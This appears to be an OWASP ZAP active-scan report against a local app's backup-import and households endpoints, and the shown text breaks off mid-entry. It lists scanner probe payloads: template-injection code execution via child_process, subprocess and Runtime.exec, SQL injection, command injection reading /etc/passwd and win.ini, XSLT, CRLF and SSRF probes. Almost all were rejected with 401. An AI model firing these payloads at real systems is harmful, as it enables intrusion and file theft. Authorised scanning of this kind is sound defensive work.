* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("Set-cookie: Tamper=4ef6fa9a-1366-411e-9700-3bada3faa9ae")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("URL='http://3274445843005029007.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("WNqIlbFrMAusHSSdiJmbSEgaUDVgkZNbcJPGaednpKjithGHiDICMXorYdsRIpbEbgLstGdilQHekmhgcPFQtoxYtfxZFmnEpUpRCpuQiSQdllEssGDrYSbmbsfmouvUTrUFRLqUjxfvSajFHQxQsAYYpXdgWERumYtrujsAGDkYBIgUNHgPpPPCrlFfHNfULeCIDHOwKmPsSVSutKsHLQZLKxqHIMLkWRHSHHtqLvqIGHjkdcQmQSVuITWDbqjIFPaIhgyPsMhHZtdaZbUkHIgUOPqxoQFFdpCiCwscDEuwSZCOBEJyXgDDkMvRgiJBwpHTrFgvhGIOXaDNUxmFTxrKciZRvaGDvSfasgDfLYgsBqDCGcygPGaSxKwJIOCHsKhhZUmvTuVhGVZpDJxeBFFcSXjeGgRxkVAfiTQUhJPDmesIcSxNyhftbfVJtyymivXCjOoNIdCdlZGKMpadRntAEVDIQvTYUTDaSSItNhWshqPjoBilVDcZGnZquxk)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("\"+response.write(674,729*986,264)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("any?\nSet-cookie: Tamper=4ef6fa9a-1366-411e-9700-3bada3faa9ae")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("any?\r\nSet-cookie: Tamper=4ef6fa9a-1366-411e-9700-3bada3faa9ae")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("any?\r\nSet-cookie: Tamper=4ef6fa9a-1366-411e-9700-3bada3faa9ae\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("any\nSet-cookie: Tamper=4ef6fa9a-1366-411e-9700-3bada3faa9ae")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("any\r\nSet-cookie: Tamper=4ef6fa9a-1366-411e-9700-3bada3faa9ae")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("any\r\nSet-cookie: Tamper=4ef6fa9a-1366-411e-9700-3bada3faa9ae\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("http://\\3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("https://3274445843005029007%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("https://3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("https://3274445843005029007.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("https://\\3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("response.write(674,729*986,264)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj 3214*2771 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj#set($x=8449*5893)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj#{4088*1860}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj${7647*6126}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj<%=9140*1737%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj<p th:text=\"${5159*6073}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj{#5565*5074}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj{4312*6783}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj{@2211*6617}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj{@math key=\"5589\" method=\"multiply\" operand=\"6527\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj{{3797*4035}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj{{91780|add:96010}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj{{=4594*7489}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("zj{{print \"9866\" \"4368\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import/
  * Node Name: `http://host.docker.internal:3299/api/backup/import/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("5;URL='https://3274445843005029007.owasp.org'")`
  * Method: `POST`
